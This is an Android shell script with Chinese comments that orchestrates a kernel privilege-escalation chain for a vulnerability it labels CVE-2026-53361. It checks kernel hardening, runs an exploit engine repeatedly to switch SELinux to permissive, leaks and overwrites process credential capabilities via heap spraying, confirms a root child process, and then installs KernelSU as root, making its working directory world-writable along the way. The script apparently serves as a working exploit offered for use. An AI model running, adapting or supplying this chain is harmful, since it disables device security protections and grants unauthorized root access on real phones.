#!/system/bin/sh
# 9.458: CVE-2026-53361 可行性链（不含 KernelSU）。
#   safegate(selinux permissive) -> credleak -> 配对写 cap -> credchild 自证 uid=0
# 退出码 0 且最后一行 EK53361_RESULT=OK 才算成功。任何阶段失败都留证据再退出。
D=${EK53361_DIR:-/data/local/tmp/ek53361}
E=$D/EK-53361
P=$D/EK-53361.profile
PROG=/data/local/tmp/uaf_progress
CHILD=/data/local/tmp/credchild
chmod 755 "$E" 2>/dev/null
echo "EK53361_START engine=$E kernel=$(uname -r)"
if [ ! -f "$E" ]; then echo "EK53361_RESULT=R9 ok=0 why=engine_missing"; exit 9; fi
if [ ! -f "$P" ]; then echo "EK53361_RESULT=R9 ok=0 why=profile_missing"; exit 9; fi
rm -f /data/local/tmp/credinfo "$CHILD"_* /data/local/tmp/credchild_go_*
: > "$PROG"

# 9.459: 管理器包名由 App 通过 EK53361_MGR 传入；post.sh 是 uid0 下跑的装 ksud 脚本，
# 53361 引擎只从 env 读 EK53361_POST 再经 argv 传给 credchild -> execprobe -> sh post.sh。
MGR=${EK53361_MGR:-}
if [ -z "$MGR" ]; then echo "EK53361_RESULT=R9 ok=0 why=no_manager"; exit 9; fi
echo "EK53361_MGR=$MGR"
# ---- 9.487 precheck：先看这颗内核允不允许装模块，避免白烧一次 fire 名额 ----
#   硬拦（必然失败，且继续跑只会弄脏 kmalloc 状态）：modules_disabled=1、lockdown 非 none。
#   只警告（会影响成功率但不至于装不上）：init_on_alloc/init_on_free、slab_nomerge、页大小。
MD=$(cat /proc/sys/kernel/modules_disabled 2>/dev/null)
LK=$(cat /sys/kernel/security/lockdown 2>/dev/null)
PC=$(tr ' ' '\n' < /proc/cmdline 2>/dev/null)
IOA=$(printf '%s\n' "$PC" | grep -c '^init_on_alloc=1')
IOF=$(printf '%s\n' "$PC" | grep -c '^init_on_free=1')
SNM=$(printf '%s\n' "$PC" | grep -c '^slab_nomerge')
PS=$(getconf PAGE_SIZE 2>/dev/null)
[ -n "$PS" ] || PS=$(grep -i '^pagesize' /proc/cpuinfo 2>/dev/null | head -n 1 | tr -dc '0-9')
echo "EK53361_PRECHECK modules_disabled=$MD lockdown=$LK init_on_alloc=$IOA init_on_free=$IOF slab_nomerge=$SNM pagesize=$PS"
case "$MD" in 1)
  echo "EK53361_PRECHECK_BLOCK=modules_disabled"
  echo "EK53361_RESULT=R0 ok=0 why=precheck_modules_disabled"
  echo "[!] /proc/sys/kernel/modules_disabled=1：这颗内核已关闭模块加载，finit_module 必 EPERM。"
  echo "[!] 本链只能做到 uid0，装模块这条路在系统层面被关死了。"
  exit 7 ;;
esac
case "$LK" in
  none*) ;;
  "")
    echo "EK53361_PRECHECK_NOTE=lockdown-unreadable" ;;
  *)
    echo "EK53361_PRECHECK_BLOCK=lockdown"
    echo "EK53361_RESULT=R0 ok=0 why=precheck_lockdown"
    echo "[!] /sys/kernel/security/lockdown=$LK：lockdown LSM 会拒绝加载未签名模块。"
    exit 7 ;;
esac
[ "$IOA" -gt 0 ] && echo "EK53361_PRECHECK_WARN=init_on_alloc（堆喷命中率会下降）"
[ "$IOF" -gt 0 ] && echo "EK53361_PRECHECK_WARN=init_on_free"
[ "$SNM" -gt 0 ] && echo "EK53361_PRECHECK_WARN=slab_nomerge"
if [ -n "$PS" ] && [ "$PS" != "4096" ]; then
  echo "EK53361_PRECHECK_WARN=pagesize_$PS（profile 按 4k 标定，命中率会下降）"
fi
# 9.478: 与上游 harness/ksu_chain.sh 一致 —— 两个 cred 偏移从 profile 读，读不到才用默认 0x44/0x34
CRED_PERM_OFF=$(sed -n 's/^cred_fsuid_off=//p' "$P" 2>/dev/null)
CRED_BSET_OFF=$(sed -n 's/^cred_caps_off=//p' "$P" 2>/dev/null)
[ -n "$CRED_PERM_OFF" ] || CRED_PERM_OFF=0x34
[ -n "$CRED_BSET_OFF" ] || CRED_BSET_OFF=0x44
SPEC="$CRED_BSET_OFF,$CRED_PERM_OFF"
echo "EK53361_CRED_OFFS caps=$CRED_BSET_OFF fsuid=$CRED_PERM_OFF"
if [ -f "$D/post.sh" ]; then
  chmod 755 "$D/post.sh" 2>/dev/null
  chmod 0777 "$D" 2>/dev/null   # 9.463: post.sh runs as uid0 without CAP_DAC_OVERRIDE; $D must be world-writable
  export EK53361_POST="$D/post.sh"
  rm -f "$D/ksu.done" "$D/post.log" /data/local/tmp/postexec_*.txt 2>/dev/null
  echo "EK53361_POST=$EK53361_POST"
fi
ENF=$(cat /sys/fs/selinux/enforce 2>/dev/null)
echo "EK53361_ENF0=$ENF"
# 9.488：删掉 9.467 那个「每 boot 只能跑一轮」的守卫。它从来没有生效过 ——
# 当时只写了「文件存在就退出」的判断，全树没有任何地方创建那个标记文件。
# 而且真机实测同一 boot 连跑四轮、第四轮全绿，说明「第二轮必挂」不成立。
# 53361 内核侧没有 99491 那种 fire_guard/PARKED 名额，同一 boot 可以反复跑；
# 只有上一轮死在 anchor/uhid 阶段时，重启一次更稳 —— 仅提示，不拦。
BOOTID=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null | tr -d " \n")
[ -n "$BOOTID" ] || BOOTID=$(cat /proc/sys/kernel/random/uuid 2>/dev/null | tr -d " \n")
echo "EK53361_BOOT=$BOOTID"
echo "EK53361_RERUN_NOTE=same-boot rerun allowed; reboot only if the last run died at anchor/uhid"
if [ "$ENF" != "0" ]; then
  n=0
  while [ "$n" -lt 3 ]; do
    n=$((n+1))
    echo "EK53361_STAGE=safegate run=$n"
    "$E" --profile "$P" chain2 --attempts 300 --gate 0 --safegate 1 --target selinux >"$D/safegate.log" 2>&1
    echo "EK53361_SAFEGATE_RC=$?"
    ENF=$(cat /sys/fs/selinux/enforce 2>/dev/null)
    echo "EK53361_ENF=$ENF"
    [ "$ENF" = "0" ] && break
  done
fi
if [ "$ENF" != "0" ]; then
  echo "-- safegate tail --"
  tail -n 12 "$D/safegate.log" 2>/dev/null
  echo "EK53361_RESULT=R1 ok=0 why=still_enforcing"
  exit 1
fi

echo "EK53361_STAGE=credleak"
# 9.495: 这里原有一行 date > "$MARK"（9.467 的「每 boot 一次」守卫）。9.488 删守卫后 $MARK 已空，
#   每轮只会在日志里刷两条 "can't create : No such file or directory"，删掉。
"$E" --profile "$P" chain2 --attempts 1 --gate 0 --wtarg credleak >"$D/credleak.log" 2>&1
echo "EK53361_CREDLEAK_RC=$?"
tail -n 8 "$D/credleak.log" 2>/dev/null
TOKEN=$(cut -d' ' -f1 /data/local/tmp/credinfo 2>/dev/null)
CPID=$(cut -d' ' -f2 /data/local/tmp/credinfo 2>/dev/null)
echo "EK53361_CRED token=$TOKEN pid=$CPID"
if [ -z "$TOKEN" ]; then
  if grep -q "anchor leak failed" "$D/credleak.log" 2>/dev/null; then
    echo "EK53361_RESULT=R11 ok=0 why=anchor_leak_failed"
    echo "[!] uhid anchor 泄漏没中：这台机本次开机的 kmalloc-16k / uhid 状态已经脏了"
    echo "[!]（常见于同一 boot 里跑过第二轮）。重启后再点一次；如仍失败，把这份日志发我。"
    exit 1
  fi
  echo "EK53361_RESULT=R2 ok=0 why=no_credinfo"
  exit 1
fi

fired() { grep -c safe_fired "$PROG" 2>/dev/null | head -1; }
BEFORE=$(fired)
[ -n "$BEFORE" ] || BEFORE=0
hit=0
n=0
while [ "$n" -lt 8 ]; do
  n=$((n+1))
  echo "EK53361_STAGE=capwrite run=$n"
  "$E" --profile "$P" chain2 --attempts 200 --gate 0 --safegate 1 --skbhost 1 --wtarg "credinfo:$SPEC" --target coremode >"$D/capwrite.log" 2>&1
  AFTER=$(fired)
  [ -n "$AFTER" ] || AFTER=0
  echo "EK53361_CAPWRITE run=$n before=$BEFORE after=$AFTER"
  if [ "$AFTER" -gt "$BEFORE" ]; then hit=1; break; fi
  BEFORE=$AFTER
done
if [ "$hit" != "1" ]; then
  echo "-- capwrite tail --"
  tail -n 12 "$D/capwrite.log" 2>/dev/null
  echo "EK53361_RESULT=R3 ok=0 why=cap_write_miss"
  exit 1
fi

echo "EK53361_STAGE=proof"
: > "/data/local/tmp/credchild_go_$TOKEN"
i=0
while [ "$i" -lt 1200 ]; do
  [ -s "$CHILD"_"$TOKEN".txt ] && break
  sleep 0.1
  i=$((i+1))
done
tail -n 6 "$D/capwrite.log" 2>/dev/null
if [ -s "$CHILD"_"$TOKEN".txt ]; then
  echo "-- credchild report --"
  cat "$CHILD"_"$TOKEN".txt
  if grep -q "uid=0" "$CHILD"_"$TOKEN".txt; then
    # uid=0 拿到后 credchild 会 exec sh post.sh 装 ksud；等它落 ksu.done 再判总体
    # slide: 引擎在 anchor 成功时写 /data/local/tmp/<dir>_slide（本轮改名后不再叫 cve53361_slide），
# 这里统一抓一份到 $D/slide，post.sh 的 bindko 直接读，不依赖固定文件名。
SL=$(grep -h -o 'EK53361_SLIDE=0x[0-9a-f]*' "$D/safegate.log" "$D/capwrite.log" 2>/dev/null | tail -n 1 | sed 's/.*=//')
if [ -z "$SL" ]; then
  for f in "$D.slide" "/data/local/tmp/ek53361_slide" "/data/local/tmp/cve53361_slide"; do
    [ -s "$f" ] && SL=$(tr -d '[:space:]' < "$f") && break
  done
fi
if [ -n "$SL" ]; then printf '%s\n' "$SL" > "$D/slide"; echo "EK53361_SLIDE_FILE=$D/slide $SL"; else echo "EK53361_SLIDE_FILE=none"; fi

echo "EK53361_STAGE=ksud"
    k=0
    stall=0
    last=-1
    # 9.479: 不再盲等 180 s。三种退出：post.sh 落了 ksu.done、post.log 已出现终局行、
    #        或者 post.log 连续 30 s 没有新字节（说明它卡住或已死）。
    while [ "$k" -lt 1800 ]; do
      [ -f "$D/ksu.done" ] && break
      grep -q 'EK53361_KSU_RESULT=' "$D/post.log" 2>/dev/null && break
      sz=$(wc -c < "$D/post.log" 2>/dev/null)
      [ -n "$sz" ] || sz=0
      if [ "$sz" = "$last" ]; then
        stall=$((stall+1))
      else
        stall=0
        last=$sz
      fi
      if [ "$stall" -ge 300 ]; then
        echo "EK53361_POSTLOG_STALL_STOP=$stall ticks size=$sz"
        break
      fi
      sleep 0.1
      k=$((k+1))
    done
    # 9.461: 无论成没成，都把证据摊开 —— 上一版（9.459）日志到这里就断了，
    # 分不清是 post.sh 没执行、还是执行了但 ksud 起不来。
    echo "EK53361_KSU_WAIT_TICKS=$k"
    EP="/data/local/tmp/execprobe_$TOKEN.txt"
    if [ -f "$EP" ]; then
      echo "-- execprobe --"
      cat "$EP"
    else
      echo "EK53361_EXECPROBE=missing $EP"
    fi
    PE="/data/local/tmp/postexec_$TOKEN.txt"
    if [ -f "$PE" ]; then
      echo "-- postexec --"
      cat "$PE"
    else
      echo "EK53361_POSTEXEC=missing $PE"
    fi
    echo "-- dir --"
    ls -l "$D" 2>/dev/null
    PL=""
    for f in "$D/post.log" /data/local/tmp/ek53361_post.log; do
      [ -f "$f" ] && PL="$f" && break
    done
    if [ -n "$PL" ]; then
      echo "EK53361_POSTLOG=$PL"
      echo "-- post.log --"
      tail -n 160 "$PL"
    else
      echo "EK53361_POSTLOG=missing"
      echo "EK53361_LOGPATH=$(cat /data/local/tmp/ek53361_logpath 2>/dev/null)"
    fi
    if [ -z "$PL" ] && [ -f "$PE" ]; then
      echo "EK53361_RESULT=R8 ok=0 why=post_exec_failed"
      exit 1
    fi
    if [ ! -f "$EP" ]; then
      echo "EK53361_RESULT=R7 ok=0 why=post_never_ran"
      exit 1
    fi
    KRES=$(grep -h 'EK53361_KSU_RESULT=' "$PL" 2>/dev/null | tail -n 1)
    echo "EK53361_KSU_VERDICT=$KRES"
    case "$KRES" in
      *"=OK"*) echo "EK53361_RESULT=OK ok=1 uid=0 ksud=1 what=root_caps+ksu"; exit 0 ;;
    esac
    MOD=$(grep -c kernelsu /proc/modules 2>/dev/null)
    [ -n "$MOD" ] || MOD=0
    SYS=$(ls -d /sys/module/kernelsu* /sys/module/ksu* 2>/dev/null | wc -l)
    [ "${SYS:-0}" -gt "${MOD:-0}" ] 2>/dev/null && MOD=$SYS
    echo "EK53361_MODULE_COUNT=$MOD"
    if [ "${MOD:-0}" -gt 0 ] 2>/dev/null; then
      echo "EK53361_RESULT=OK ok=1 uid=0 ksud=1 what=module_live"
      exit 0
    fi
    echo "EK53361_RESULT=R6 ok=0 why=ksud_not_loaded"
    exit 1
  fi
  echo "EK53361_RESULT=R4 ok=0 why=child_not_uid0"
  exit 1
fi
echo "EK53361_RESULT=R5 ok=0 why=no_child_report"
exit 1
